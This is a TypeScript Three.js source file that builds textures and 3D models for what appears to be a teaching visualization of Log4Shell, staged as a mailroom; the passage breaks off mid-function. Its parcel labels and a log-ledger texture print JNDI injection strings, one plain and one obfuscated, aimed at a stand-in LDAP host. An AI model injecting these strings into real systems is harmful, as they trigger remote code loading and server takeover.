import * as THREE from 'three';

export interface MailroomPbrPalette {
  tileFloorMat: THREE.MeshStandardMaterial;
  asphaltStreetMat: THREE.MeshStandardMaterial;
  brickWallMat: THREE.MeshStandardMaterial;
  plasterWallMat: THREE.MeshStandardMaterial;
  annexBrickMat: THREE.MeshStandardMaterial;
  copperPressMat: THREE.MeshStandardMaterial;
  brushedBrassMat: THREE.MeshStandardMaterial;
  castIronMat: THREE.MeshStandardMaterial;
  steelFrameMat: THREE.MeshStandardMaterial;
  timberRackMat: THREE.MeshStandardMaterial;
  beltRubberMat: THREE.MeshStandardMaterial;
  kraftParcelMat: THREE.MeshStandardMaterial;
  parchmentMat: THREE.MeshStandardMaterial;
  clerkApronMat: THREE.MeshStandardMaterial;
  clerkShirtMat: THREE.MeshStandardMaterial;
  clerkSkinMat: THREE.MeshStandardMaterial;
  crimsonAlertMat: THREE.MeshStandardMaterial;
  skyCameraMat: THREE.MeshStandardMaterial;
  emeraldAirlockMat: THREE.MeshStandardMaterial;
  amberLampMat: THREE.MeshStandardMaterial;
  pneumaticGlassMat: THREE.MeshPhysicalMaterial;
  cutawayGlassMat: THREE.MeshPhysicalMaterial;
  darkChassisMat: THREE.MeshStandardMaterial;
  beltTexture: THREE.CanvasTexture;
  parcelLabelTexture: THREE.CanvasTexture;
  obfLabelTexture: THREE.CanvasTexture;
  ledgerPaperTexture: THREE.CanvasTexture;
  literalShieldTexture: THREE.CanvasTexture;
}

// ---------------------------------------------------------------------------
// Procedural Industrial Mailroom Textures (Zero External 404s, Full Disposal)
// ---------------------------------------------------------------------------

function createTerrazzoFloorMaps(track: THREE.Texture[]): {
  map: THREE.CanvasTexture;
  bumpMap: THREE.CanvasTexture;
} {
  const c = document.createElement('canvas');
  c.width = 512;
  c.height = 512;
  const ctx = c.getContext('2d');
  if (ctx) {
    ctx.fillStyle = '#475569';
    ctx.fillRect(0, 0, 512, 512);
    for (let y = 0; y < 8; y++) {
      for (let x = 0; x < 8; x++) {
        const even = (x + y) % 2 === 0;
        ctx.fillStyle = even ? '#64748b' : '#526277';
        ctx.fillRect(x * 64 + 2, y * 64 + 2, 60, 60);
        ctx.fillStyle = 'rgba(241, 245, 249, 0.08)';
        ctx.fillRect(x * 64 + 4, y * 64 + 4, 56, 6);
      }
    }
    // Subtle recessed brass expansion joints
    ctx.strokeStyle = 'rgba(217, 179, 86, 0.35)';
    ctx.lineWidth = 3;
    ctx.strokeRect(1, 1, 510, 510);
  }
  const map = new THREE.CanvasTexture(c);
  map.colorSpace = THREE.SRGBColorSpace;
  map.wrapS = map.wrapT = THREE.RepeatWrapping;
  map.repeat.set(5, 3);
  map.anisotropy = 4;
  track.push(map);

  const b = document.createElement('canvas');
  b.width = 256;
  b.height = 256;
  const bctx = b.getContext('2d');
  if (bctx) {
    bctx.fillStyle = '#cccccc';
    bctx.fillRect(0, 0, 256, 256);
    bctx.strokeStyle = '#444444';
    bctx.lineWidth = 3;
    for (let i = 0; i <= 256; i += 32) {
      bctx.beginPath();
      bctx.moveTo(0, i);
      bctx.lineTo(256, i);
      bctx.stroke();
      bctx.beginPath();
      bctx.moveTo(i, 0);
      bctx.lineTo(i, 256);
      bctx.stroke();
    }
  }
  const bumpMap = new THREE.CanvasTexture(b);
  bumpMap.colorSpace = THREE.NoColorSpace;
  bumpMap.wrapS = bumpMap.wrapT = THREE.RepeatWrapping;
  bumpMap.repeat.set(5, 3);
  track.push(bumpMap);
  return { map, bumpMap };
}

function createBrickMaps(
  tones: string[],
  mortarHex: string,
  track: THREE.Texture[]
): { map: THREE.CanvasTexture; bumpMap: THREE.CanvasTexture } {
  const c = document.createElement('canvas');
  c.width = 512;
  c.height = 512;
  const ctx = c.getContext('2d');
  if (ctx) {
    ctx.fillStyle = mortarHex;
    ctx.fillRect(0, 0, 512, 512);
    const rows = 12;
    const rowH = 512 / rows;
    for (let r = 0; r < rows; r++) {
      const shift = (r % 2) * 42;
      for (let col = -1; col < 7; col++) {
        const x = col * 84 + shift;
        const y = r * rowH;
        ctx.fillStyle = tones[Math.abs(r * 5 + col * 11) % tones.length];
        ctx.fillRect(x + 3, y + 3, 78, rowH - 6);
        ctx.fillStyle = 'rgba(255,255,255,0.08)';
        ctx.fillRect(x + 4, y + 4, 76, 4);
      }
    }
  }
  const map = new THREE.CanvasTexture(c);
  map.colorSpace = THREE.SRGBColorSpace;
  map.wrapS = map.wrapT = THREE.RepeatWrapping;
  map.repeat.set(3, 2);
  map.anisotropy = 4;
  track.push(map);

  const b = document.createElement('canvas');
  b.width = 256;
  b.height = 256;
  const bctx = b.getContext('2d');
  if (bctx) {
    bctx.fillStyle = '#383838';
    bctx.fillRect(0, 0, 256, 256);
    const rows = 12;
    const rowH = 256 / rows;
    bctx.fillStyle = '#cfcfcf';
    for (let r = 0; r < rows; r++) {
      const shift = (r % 2) * 21;
      for (let col = -1; col < 7; col++) {
        bctx.fillRect(col * 42 + shift + 2, r * rowH + 2, 38, rowH - 4);
      }
    }
  }
  const bumpMap = new THREE.CanvasTexture(b);
  bumpMap.colorSpace = THREE.NoColorSpace;
  bumpMap.wrapS = bumpMap.wrapT = THREE.RepeatWrapping;
  bumpMap.repeat.set(3, 2);
  track.push(bumpMap);
  return { map, bumpMap };
}

function createBeltRubberMap(track: THREE.Texture[]): THREE.CanvasTexture {
  const c = document.createElement('canvas');
  c.width = 256;
  c.height = 256;
  const ctx = c.getContext('2d');
  if (ctx) {
    ctx.fillStyle = '#1e293b';
    ctx.fillRect(0, 0, 256, 256);
    for (let x = 0; x < 256; x += 32) {
      ctx.fillStyle = '#334155';
      ctx.fillRect(x, 0, 10, 256);
      ctx.fillStyle = '#0f172a';
      ctx.fillRect(x + 10, 0, 4, 256);
    }
    // Yellow conveyor direction chevrons
    ctx.strokeStyle = 'rgba(250, 204, 21, 0.35)';
    ctx.lineWidth = 4;
    for (let x = 20; x < 256; x += 64) {
      ctx.beginPath();
      ctx.moveTo(x - 10, 96);
      ctx.lineTo(x + 8, 128);
      ctx.lineTo(x - 10, 160);
      ctx.stroke();
    }
  }
  const tex = new THREE.CanvasTexture(c);
  tex.colorSpace = THREE.SRGBColorSpace;
  tex.wrapS = tex.wrapT = THREE.RepeatWrapping;
  tex.repeat.set(4, 1);
  track.push(tex);
  return tex;
}

function createBrushedAlloyMap(
  baseHex: string,
  streakHex: string,
  track: THREE.Texture[]
): THREE.CanvasTexture {
  const c = document.createElement('canvas');
  c.width = 256;
  c.height = 256;
  const ctx = c.getContext('2d');
  if (ctx) {
    ctx.fillStyle = baseHex;
    ctx.fillRect(0, 0, 256, 256);
    ctx.strokeStyle = streakHex;
    for (let i = 0; i < 140; i++) {
      ctx.globalAlpha = 0.08 + (i % 4) * 0.025;
      const y = (i * 15) % 256;
      ctx.beginPath();
      ctx.moveTo(0, y);
      ctx.lineTo(256, y + ((i % 3) - 1) * 2);
      ctx.stroke();
    }
  }
  const tex = new THREE.CanvasTexture(c);
  tex.colorSpace = THREE.SRGBColorSpace;
  tex.wrapS = tex.wrapT = THREE.RepeatWrapping;
  track.push(tex);
  return tex;
}

function createParcelLabelTexture(
  line1: string,
  line2: string,
  borderHex: string,
  track: THREE.Texture[]
): THREE.CanvasTexture {
  const c = document.createElement('canvas');
  c.width = 512;
  c.height = 256;
  const ctx = c.getContext('2d');
  if (ctx) {
    ctx.fillStyle = '#fffbeb';
    ctx.fillRect(0, 0, 512, 256);
    ctx.strokeStyle = borderHex;
    ctx.lineWidth = 12;
    ctx.strokeRect(10, 10, 492, 236);

    ctx.fillStyle = borderHex;
    ctx.fillRect(16, 16, 480, 52);
    ctx.fillStyle = '#ffffff';
    ctx.font = '800 24px ui-monospace, SFMono-Regular, monospace';
    ctx.fillText('RETURN ADDRESS · X-API-VERSION', 30, 50);

    ctx.fillStyle = '#1e293b';
    ctx.font = '800 27px ui-monospace, SFMono-Regular, monospace';
    ctx.fillText(line1, 28, 128);
    ctx.fillStyle = '#be123c';
    ctx.font = '700 22px ui-monospace, SFMono-Regular, monospace';
    ctx.fillText(line2, 28, 176);

    // Barcode stripes along bottom
    ctx.fillStyle = '#0f172a';
    for (let x = 32; x < 460; x += 14) {
      const w = x % 28 === 0 ? 7 : 3;
      ctx.fillRect(x, 198, w, 34);
    }
  }
  const tex = new THREE.CanvasTexture(c);
  tex.colorSpace = THREE.SRGBColorSpace;
  tex.anisotropy = 4;
  track.push(tex);
  return tex;
}

function createLedgerPaperTexture(track: THREE.Texture[]): THREE.CanvasTexture {
  const c = document.createElement('canvas');
  c.width = 512;
  c.height = 256;
  const ctx = c.getContext('2d');
  if (ctx) {
    ctx.fillStyle = '#fefce8';
    ctx.fillRect(0, 0, 512, 256);
    ctx.strokeStyle = 'rgba(148, 163, 184, 0.45)';
    ctx.lineWidth = 2;
    for (let y = 32; y < 240; y += 32) {
      ctx.beginPath();
      ctx.moveTo(16, y);
      ctx.lineTo(496, y);
      ctx.stroke();
    }
    ctx.fillStyle = '#0f172a';
    ctx.font = '700 18px ui-monospace, monospace';
    ctx.fillText('INFO  2021-12-10  /api/v2/health  200 OK', 24, 54);
    ctx.fillStyle = '#be123c';
    ctx.fillText('WARN  HDR: ${jndi:ldap://198.51.100.42:1389/a}', 24, 118);
    ctx.fillStyle = '#047857';
    ctx.fillText('INFO  LITERAL INK ONLY · NO LOOKUP EXEC', 24, 182);
  }
  const tex = new THREE.CanvasTexture(c);
  tex.colorSpace = THREE.SRGBColorSpace;
  tex.wrapS = tex.wrapT = THREE.RepeatWrapping;
  track.push(tex);
  return tex;
}

export function createMailroomPlaqueTexture(
  title: string,
  subtitle: string,
  accentHex: string,
  track: THREE.Texture[]
): THREE.CanvasTexture {
  const c = document.createElement('canvas');
  c.width = 512;
  c.height = 160;
  const ctx = c.getContext('2d');
  if (ctx) {
    ctx.fillStyle = '#0f172a';
    ctx.fillRect(0, 0, 512, 160);
    ctx.strokeStyle = accentHex;
    ctx.lineWidth = 8;
    ctx.strokeRect(8, 8, 496, 144);
    ctx.fillStyle = '#d4af37';
    for (const [rx, ry] of [
      [24, 24],
      [488, 24],
      [24, 136],
      [488, 136],
    ]) {
      ctx.beginPath();
      ctx.arc(rx, ry, 6, 0, Math.PI * 2);
      ctx.fill();
    }
    ctx.fillStyle = '#f8fafc';
    ctx.font = '800 32px system-ui, -apple-system, sans-serif';
    ctx.textAlign = 'center';
    ctx.fillText(title, 256, 74);
    ctx.fillStyle = accentHex;
    ctx.font = '700 21px ui-monospace, SFMono-Regular, monospace';
    ctx.fillText(subtitle, 256, 118);
  }
  const tex = new THREE.CanvasTexture(c);
  tex.colorSpace = THREE.SRGBColorSpace;
  tex.anisotropy = 4;
  track.push(tex);
  return tex;
}

export function createMailroomPbrPalette(
  track: THREE.Texture[],
  isSoftwareGl = false
): MailroomPbrPalette {
  const tiles = createTerrazzoFloorMaps(track);
  const brick = createBrickMaps(
    ['#9a4b3c', '#8c4234', '#a85544', '#7f3c30'],
    '#cbd5e1',
    track
  );
  const annexBrick = createBrickMaps(
    ['#3b4252', '#2e3440', '#434c5e', '#353c4a'],
    '#1e293b',
    track
  );
  const beltTexture = createBeltRubberMap(track);
  const copperTex = createBrushedAlloyMap('#b85d24', '#fed7aa', track);
  const brassTex = createBrushedAlloyMap('#cfa13e', '#fef08a', track);
  const steelTex = createBrushedAlloyMap('#64748b', '#e2e8f0', track);
  const parcelLabelTexture = createParcelLabelTexture(
    '${jndi:ldap://198.51.100.42',
    ':1389/BlueprintObj}',
    '#e11d48',
    track
  );
  const obfLabelTexture = createParcelLabelTexture(
    '${${lower:j}ndi:${lower:l}dap',
    '://198.51.100.42:1389/a}',
    '#f59e0b',
    track
  );
  const ledgerPaperTexture = createLedgerPaperTexture(track);
  const literalShieldTexture = createMailroomPlaqueTexture(
    'LOG4J 2.17.1+ LITERAL',
    'PLAIN INK ONLY · LOOKUPS REMOVED',
    '#10B981',
    track
  );

  return {
    tileFloorMat: new THREE.MeshStandardMaterial({
      color: 0xffffff,
      map: tiles.map,
      bumpMap: tiles.bumpMap,
      bumpScale: 0.03,
      roughness: 0.62,
      metalness: 0.08,
    }),
    asphaltStreetMat: new THREE.MeshStandardMaterial({
      color: 0x334155,
      roughness: 0.9,
      metalness: 0.04,
    }),
    brickWallMat: new THREE.MeshStandardMaterial({
      color: 0xffffff,
      map: brick.map,
      bumpMap: brick.bumpMap,
      bumpScale: 0.045,
      roughness: 0.86,
      metalness: 0.04,
    }),
    plasterWallMat: new THREE.MeshStandardMaterial({
      color: 0xede7dc,
      roughness: 0.84,
      metalness: 0.02,
    }),
    annexBrickMat: new THREE.MeshStandardMaterial({
      color: 0xffffff,
      map: annexBrick.map,
      bumpMap: annexBrick.bumpMap,
      bumpScale: 0.05,
      roughness: 0.88,
      metalness: 0.08,
    }),
    copperPressMat: new THREE.MeshStandardMaterial({
      color: 0xffffff,
      map: copperTex,
      roughness: 0.28,
      metalness: 0.84,
    }),
    brushedBrassMat: new THREE.MeshStandardMaterial({
      color: 0xffffff,
      map: brassTex,
      roughness: 0.24,
      metalness: 0.88,
    }),
    castIronMat: new THREE.MeshStandardMaterial({
      color: 0x1e2530,
      roughness: 0.52,
      metalness: 0.78,
    }),
    steelFrameMat: new THREE.MeshStandardMaterial({
      color: 0xffffff,
      map: steelTex,
      roughness: 0.36,
      metalness: 0.76,
    }),
    timberRackMat: new THREE.MeshStandardMaterial({
      color: 0x8b5a2b,
      roughness: 0.68,
      metalness: 0.05,
    }),
    beltRubberMat: new THREE.MeshStandardMaterial({
      color: 0xffffff,
      map: beltTexture,
      roughness: 0.82,
      metalness: 0.08,
    }),
    kraftParcelMat: new THREE.MeshStandardMaterial({
      color: 0xc89552,
      roughness: 0.84,
      metalness: 0.02,
    }),
    parchmentMat: new THREE.MeshStandardMaterial({
      color: 0xfefce8,
      roughness: 0.86,
      metalness: 0.02,
    }),
    clerkApronMat: new THREE.MeshStandardMaterial({
      color: 0x1d4ed8,
      roughness: 0.76,
      metalness: 0.05,
    }),
    clerkShirtMat: new THREE.MeshStandardMaterial({
      color: 0xf1f5f9,
      roughness: 0.8,
      metalness: 0.02,
    }),
    clerkSkinMat: new THREE.MeshStandardMaterial({
      color: 0xf1c29b,
      roughness: 0.68,
      metalness: 0.02,
    }),
    crimsonAlertMat: new THREE.MeshStandardMaterial({
      color: 0xf43f5e,
      emissive: 0xe11d48,
      emissiveIntensity: 0.95,
      roughness: 0.28,
      metalness: 0.24,
    }),
    skyCameraMat: new THREE.MeshStandardMaterial({
      color: 0x38bdf8,
      emissive: 0x0284c7,
      emissiveIntensity: 0.95,
      roughness: 0.24,
      metalness: 0.32,
    }),
    emeraldAirlockMat: new THREE.MeshStandardMaterial({
      color: 0x10b981,
      emissive: 0x059669,
      emissiveIntensity: 1.0,
      roughness: 0.22,
      metalness: 0.28,
    }),
    amberLampMat: new THREE.MeshStandardMaterial({
      color: 0xfef08a,
      emissive: 0xf59e0b,
      emissiveIntensity: 1.45,
      roughness: 0.2,
      metalness: 0.15,
    }),
    pneumaticGlassMat: new THREE.MeshPhysicalMaterial({
      color: 0xe0f2fe,
      roughness: 0.08,
      metalness: 0.04,
      transmission: isSoftwareGl ? 0 : 0.76,
      thickness: 0.16,
      ior: 1.46,
      transparent: true,
      opacity: isSoftwareGl ? 0.24 : 0.84,
      depthWrite: false,
    }),
    cutawayGlassMat: new THREE.MeshPhysicalMaterial({
      color: 0xdbeafe,
      roughness: 0.1,
      metalness: 0.04,
      transmission: isSoftwareGl ? 0 : 0.72,
      thickness: 0.14,
      ior: 1.48,
      transparent: true,
      opacity: isSoftwareGl ? 0.14 : 0.76,
      depthWrite: false,
    }),
    darkChassisMat: new THREE.MeshStandardMaterial({
      color: 0x0f172a,
      roughness: 0.56,
      metalness: 0.45,
    }),
    beltTexture,
    parcelLabelTexture,
    obfLabelTexture,
    ledgerPaperTexture,
    literalShieldTexture,
  };
}

// ---------------------------------------------------------------------------
// 1. Automated Corporate Mailroom Hall & Exterior Street Cross-Section
// ---------------------------------------------------------------------------

export interface MailroomEnvironmentOptions {
  hallWidth?: number;
  hallLeftX?: number;
  hallRightX?: number;
  includeStreetSplit?: boolean;
  includeMailCubbies?: boolean;
}

export function buildMailroomEnvironment(
  palette: MailroomPbrPalette,
  opts: MailroomEnvironmentOptions = {}
): THREE.Group {
  const {
    hallWidth = 15.6,
    hallLeftX = -7.8,
    hallRightX = 7.8,
    includeStreetSplit = false,
    includeMailCubbies = true,
  } = opts;

  const group = new THREE.Group();

  if (includeStreetSplit) {
    // Left Corporate Mailroom Interior Floor (up to street wall at x = 1.6)
    const mailroomW = 10.6;
    const mailroomFloor = new THREE.Mesh(
      new THREE.BoxGeometry(mailroomW, 0.34, 7.6),
      palette.tileFloorMat
    );
    mailroomFloor.position.set(-3.7, 0.11, 0.2);
    mailroomFloor.receiveShadow = true;
    group.add(mailroomFloor);

    // Asphalt City Street between Mailroom Wall and Unverified Annex Warehouse!
    const street = new THREE.Mesh(
      new THREE.BoxGeometry(14.0, 0.24, 9.5),
      palette.asphaltStreetMat
    );
    street.position.set(5.4, 0.02, -0.4);
    street.receiveShadow = true;
    group.add(street);

    // Raised concrete curb along mailroom exterior edge
    const curb = new THREE.Mesh(
      new THREE.BoxGeometry(0.32, 0.2, 7.6),
      palette.steelFrameMat
    );
    curb.position.set(1.68, 0.16, 0.2);
    group.add(curb);

    // Yellow street center dashed lane lines
    for (let z = -2.4; z <= 2.4; z += 1.2) {
      const dash = new THREE.Mesh(
        new THREE.BoxGeometry(0.14, 0.02, 0.65),
        palette.amberLampMat
      );
      dash.position.set(2.85, 0.15, z);
      group.add(dash);
    }

    // Heritage Brick & Plaster Back Wall for the Corporate Mailroom side
    const backWall = new THREE.Mesh(
      new THREE.BoxGeometry(mailroomW, 5.4, 0.34),
      palette.plasterWallMat
    );
    backWall.position.set(-3.7, 2.9, -3.35);
    backWall.receiveShadow = true;
    group.add(backWall);

    const brickDado = new THREE.Mesh(
      new THREE.BoxGeometry(mailroomW + 0.04, 1.55, 0.38),
      palette.brickWallMat
    );
    brickDado.position.set(-3.7, 0.98, -3.33);
    group.add(brickDado);

    // Cutaway Exterior Brick Wall Divider at x = 1.55 with framed masonry portal & brass port for the glass vacuum tube
    const divBottom = new THREE.Mesh(
      new THREE.BoxGeometry(0.36, 2.25, 6.4),
      palette.brickWallMat
    );
    divBottom.position.set(1.55, 1.34, -0.2);
    divBottom.castShadow = true;
    divBottom.receiveShadow = true;
    group.add(divBottom);

    const divTop = new THREE.Mesh(
      new THREE.BoxGeometry(0.36, 1.65, 6.4),
      palette.brickWallMat
    );
    divTop.position.set(1.55, 4.72, -0.2);
    group.add(divTop);

    // Solid rear & front brick piers bridging bottom wall to upper parapet so nothing ever floats
    const rearPier = new THREE.Mesh(
      new THREE.BoxGeometry(0.38, 1.56, 2.75),
      palette.brickWallMat
    );
    rearPier.position.set(1.55, 3.18, -2.02);
    group.add(rearPier);

    const frontPier = new THREE.Mesh(
      new THREE.BoxGeometry(0.38, 1.56, 1.85),
      palette.brickWallMat
    );
    frontPier.position.set(1.55, 3.18, 2.08);
    group.add(frontPier);

    // Cast-iron steel portal frame (lintel, sill & jambs) surrounding the vacuum tube pass-through
    const portalLintel = new THREE.Mesh(
      new THREE.BoxGeometry(0.46, 0.16, 2.0),
      palette.castIronMat
    );
    portalLintel.position.set(1.55, 3.92, 0.2);
    group.add(portalLintel);

    const portalSill = new THREE.Mesh(
      new THREE.BoxGeometry(0.46, 0.16, 2.0),
      palette.castIronMat
    );
    portalSill.position.set(1.55, 2.42, 0.2);
    group.add(portalSill);

    for (const jz of [-0.66, 1.12]) {
      const jamb = new THREE.Mesh(
        new THREE.BoxGeometry(0.44, 1.56, 0.14),
        palette.castIronMat
      );
      jamb.position.set(1.55, 3.17, jz);
      group.add(jamb);
    }

    // Brass tube flange ring where the vacuum tube pierces the exterior wall
    const wallFlange = new THREE.Mesh(
      new THREE.TorusGeometry(0.46, 0.08, 10, 22),
      palette.brushedBrassMat
    );
    wallFlange.rotation.y = Math.PI / 2;
    wallFlange.position.set(1.55, 3.05, 0.2);
    group.add(wallFlange);
  } else {
    // Full enclosed Corporate Mailroom Hall (Steps 1, 2, Memory Forensics)
    const w = Math.max(hallWidth, hallRightX - hallLeftX);
    const cx = (hallLeftX + hallRightX) * 0.5;
    const floor = new THREE.Mesh(
      new THREE.BoxGeometry(w, 0.34, 8.4),
      palette.tileFloorMat
    );
    floor.position.set(cx, 0.11, 0.3);
    floor.receiveShadow = true;
    group.add(floor);

    // Rear wall with brick dado + plaster upper + industrial factory windows
    const backWall = new THREE.Mesh(
      new THREE.BoxGeometry(w, 5.8, 0.34),
      palette.plasterWallMat
    );
    backWall.position.set(cx, 3.05, -3.35);
    backWall.receiveShadow = true;
    group.add(backWall);

    const brickDado = new THREE.Mesh(
      new THREE.BoxGeometry(w + 0.04, 1.55, 0.38),
      palette.brickWallMat
    );
    brickDado.position.set(cx, 0.98, -3.33);
    group.add(brickDado);

    // Enclosing Left & Right Room Walls so no void ever peeks past edges
    for (const side of [-1, 1]) {
      const sideWall = new THREE.Mesh(
        new THREE.BoxGeometry(0.34, 5.8, 8.6),
        palette.plasterWallMat
      );
      sideWall.position.set(cx + side * (w * 0.5 - 0.1), 3.05, 0.6);
      group.add(sideWall);
    }

    // Industrial steel-framed factory windows along upper rear wall
    for (const wx of [-3.6, 0.0, 3.6]) {
      const winFrame = new THREE.Mesh(
        new THREE.BoxGeometry(2.3, 1.85, 0.14),
        palette.castIronMat
      );
      winFrame.position.set(wx, 3.55, -3.14);
      group.add(winFrame);
      const winPane = new THREE.Mesh(
        new THREE.BoxGeometry(2.08, 1.64, 0.16),
        new THREE.MeshStandardMaterial({
          color: 0xdbeafe,
          emissive: 0xbae6fd,
          emissiveIntensity: 0.35,
          roughness: 0.15,
        })
      );
      winPane.position.set(wx, 3.55, -3.13);
      group.add(winPane);
      // Mullion crossbars
      const vBar = new THREE.Mesh(
        new THREE.BoxGeometry(0.08, 1.72, 0.18),
        palette.castIronMat
      );
      vBar.position.set(wx, 3.55, -3.12);
      group.add(vBar);
      const hBar = new THREE.Mesh(
        new THREE.BoxGeometry(2.14, 0.08, 0.18),
        palette.castIronMat
      );
      hBar.position.set(wx, 3.55, -3.12);
      group.add(hBar);
    }
  }

  // Overhead Industrial Pendant Lamps casting warm factory glow
  const lampXs = includeStreetSplit ? [-5.5, -1.6] : [-3.8, 0.0, 3.8];
  for (const lx of lampXs) {
    const cord = new THREE.Mesh(
      new THREE.CylinderGeometry(0.02, 0.02, 1.0, 6),
      palette.castIronMat
    );
    cord.position.set(lx, 5.55, -0.4);
    group.add(cord);
    const shade = new THREE.Mesh(
      new THREE.ConeGeometry(0.42, 0.24, 14),
      palette.castIronMat
    );
    shade.position.set(lx, 5.02, -0.4);
    group.add(shade);
    const bulb = new THREE.Mesh(
      new THREE.SphereGeometry(0.11, 10, 10),
      palette.amberLampMat
    );
    bulb.position.set(lx, 4.9, -0.4);
    group.add(bulb);
  }

  // Wooden Mailroom Pigeonhole Sorting Racks & Stacked Kraft Boxes against rear wall
  if (includeMailCubbies) {
    const rackXs = includeStreetSplit ? [-6.4] : [-5.8, 5.8];
    for (const rx of rackXs) {
      const rack = new THREE.Group();
      rack.position.set(rx, 0.28, -2.75);
      const cabinet = new THREE.Mesh(
        new THREE.BoxGeometry(1.9, 2.55, 0.56),
        palette.timberRackMat
      );
      cabinet.position.y = 1.28;
      cabinet.castShadow = true;
      rack.add(cabinet);

      // Cubby slots filled with envelopes & parcel bundles
      for (let row = 0; row < 4; row++) {
        for (let col = 0; col < 3; col++) {
          const slot = new THREE.Mesh(
            new THREE.BoxGeometry(0.5, 0.42, 0.44),
            palette.darkChassisMat
          );
          slot.position.set(-0.56 + col * 0.56, 0.52 + row * 0.54, 0.1);
          rack.add(slot);

          if ((row + col) % 2 === 0) {
            const stack = new THREE.Mesh(
              new THREE.BoxGeometry(0.38, 0.16, 0.34),
              palette.parchmentMat
            );
            stack.position.set(-0.56 + col * 0.56, 0.4 + row * 0.54, 0.14);
            rack.add(stack);
          }
        }
      }
      group.add(rack);
    }
  }

  return group;
}

// ---------------------------------------------------------------------------
// 2. Kraft Delivery Parcel With Twine & Crisp Stamped Return-Address Label
// ---------------------------------------------------------------------------

export function buildLabeledParcel(
  palette: MailroomPbrPalette,
  useObfuscatedLabel = false
): THREE.Group {
  const parcel = new THREE.Group();

  const box = new THREE.Mesh(
    new THREE.BoxGeometry(0.94, 0.58, 0.72),
    palette.kraftParcelMat
  );
  box.position.y = 0.29;
  box.castShadow = true;
  box.receiveShadow = true;
  parcel.add(box);

  // Twine straps wrapping around parcel
  const strap1 = new THREE.Mesh(
    new THREE.BoxGeometry(0.96, 0.6, 0.05),
    palette.parchmentMat
  );
  strap1.position.y = 0.29;
  parcel.add(strap1);
  const strap2 = new THREE.Mesh(
    new THREE.BoxGeometry(0.05, 0.6, 0.74),
    palette.parchmentMat
  );
  strap2.position.y = 0.29;
  parcel.add(strap2);

  // Stamped Shipping Label affixed to top & front face!
  const labelMat = new THREE.MeshStandardMaterial({
    color: 0xffffff,
    map: useObfuscatedLabel
      ? palette.obfLabelTexture
      : palette.parcelLabelTexture,
    roughness: 0.45,
  });
  const topLabel = new THREE.Mesh(
    new THREE.BoxGeometry(0.76, 0.02, 0.4),
    labelMat
  );
  topLabel.position.set(0, 0.59, 0.04);
  parcel.add(topLabel);

  const frontLabel = new THREE.Mesh(
    new THREE.BoxGeometry(0.76, 0.38, 0.02),
    labelMat
  );
  frontLabel.position.set(0, 0.31, 0.37);
  parcel.add(frontLabel);

  // Red wax seal stamp on corner
  const wax = new THREE.Mesh(
    new THREE.CylinderGeometry(0.08, 0.08, 0.025, 12),
    palette.crimsonAlertMat
  );
  wax.position.set(0.32, 0.6, -0.2);
  parcel.add(wax);

  return parcel;
}

// ---------------------------------------------------------------------------
// 3. Sorting Belt Conveyor & Front-Desk Arch Camera (EDGE-GW-02 / Suricata)
// ---------------------------------------------------------------------------

export interface SortingConveyorAssembly {
  group: THREE.Group;
  cameraLens: THREE.Mesh;
  scanCurtain: THREE.Mesh;
  rollers: THREE.Mesh[];
}

export function buildSortingConveyorWithArchCamera(
  palette: MailroomPbrPalette,
  length = 4.6
): SortingConveyorAssembly {
  const group = new THREE.Group();
  const rollers: THREE.Mesh[] = [];

  // Heavy Cast-Iron A-Frame Conveyor Support Legs
  const halfL = length * 0.5;
  for (const lx of [-halfL + 0.45, 0, halfL - 0.45]) {
    for (const lz of [-0.56, 0.56]) {
      const leg = new THREE.Mesh(
        new THREE.BoxGeometry(0.11, 0.92, 0.11),
        palette.castIronMat
      );
      leg.position.set(lx, 0.46, lz);
      leg.castShadow = true;
      group.add(leg);
    }
  }

  // Steel Side Guard Rails
  for (const rz of [-0.62, 0.62]) {
    const rail = new THREE.Mesh(
      new THREE.BoxGeometry(length + 0.14, 0.22, 0.08),
      palette.steelFrameMat
    );
    rail.position.set(0, 0.96, rz);
    rail.castShadow = true;
    group.add(rail);
  }

  // Moving Ribbed Rubber Conveyor Belt Surface
  const belt = new THREE.Mesh(
    new THREE.BoxGeometry(length, 0.14, 1.14),
    palette.beltRubberMat
  );
  belt.position.set(0, 0.96, 0);
  belt.receiveShadow = true;
  group.add(belt);

  // Rotating Steel End & Under-Rollers
  for (const rx of [-halfL, halfL]) {
    const roller = new THREE.Mesh(
      new THREE.CylinderGeometry(0.11, 0.11, 1.2, 14),
      palette.brushedBrassMat
    );
    roller.rotation.x = Math.PI / 2;
    roller.position.set(rx, 0.96, 0);
    group.add(roller);
    rollers.push(roller);
  }

  // Front-Desk Blue Security Arch Camera straddling the sorting conveyor!
  for (const az of [-0.74, 0.74]) {
    const pillar = new THREE.Mesh(
      new THREE.BoxGeometry(0.18, 2.32, 0.18),
      palette.steelFrameMat
    );
    pillar.position.set(0, 1.16, az);
    pillar.castShadow = true;
    group.add(pillar);
  }
  const archTop = new THREE.Mesh(
    new THREE.BoxGeometry(0.46, 0.28, 1.72),
    palette.darkChassisMat
  );
  archTop.position.set(0, 2.38, 0);
  archTop.castShadow = true;
  group.add(archTop);

  // Twin Blue Optical Camera Lenses & Status Strip
  const cameraLens = new THREE.Mesh(
    new THREE.CylinderGeometry(0.2, 0.14, 0.24, 16),
    palette.skyCameraMat.clone()
  );
  cameraLens.position.set(0, 2.18, 0);
  group.add(cameraLens);

  const scanCurtainMat = new THREE.MeshBasicMaterial({
    color: 0x38bdf8,
    transparent: true,
    opacity: 0.22,
    side: THREE.DoubleSide,
    depthWrite: false,
  });
  const scanCurtain = new THREE.Mesh(
    new THREE.PlaneGeometry(1.2, 1.25),
    scanCurtainMat
  );
  scanCurtain.rotation.y = Math.PI / 2;
  scanCurtain.position.set(0, 1.56, 0);
  group.add(scanCurtain);

  return { group, cameraLens, scanCurtain, rollers };
}

// ---------------------------------------------------------------------------
// 4. Automated Copper Mailroom Printing Press (Log4j2 MessagePatternConverter)
// ---------------------------------------------------------------------------

export interface CopperPressAssembly {
  group: THREE.Group;
  cutawayHood: THREE.Group;
  gears: THREE.Group[];
  inkRollers: THREE.Mesh[];
  literalShield: THREE.Group;
  pressureNeedle: THREE.Mesh;
}

function buildToothedGear(
  radius: number,
  toothCount: number,
  mat: THREE.Material,
  hubMat: THREE.Material
): THREE.Group {
  const gear = new THREE.Group();
  const disc = new THREE.Mesh(
    new THREE.CylinderGeometry(radius, radius, 0.14, 18),
    mat
  );
  disc.rotation.x = Math.PI / 2;
  gear.add(disc);

  const hub = new THREE.Mesh(
    new THREE.CylinderGeometry(radius * 0.34, radius * 0.34, 0.2, 12),
    hubMat
  );
  hub.rotation.x = Math.PI / 2;
  gear.add(hub);

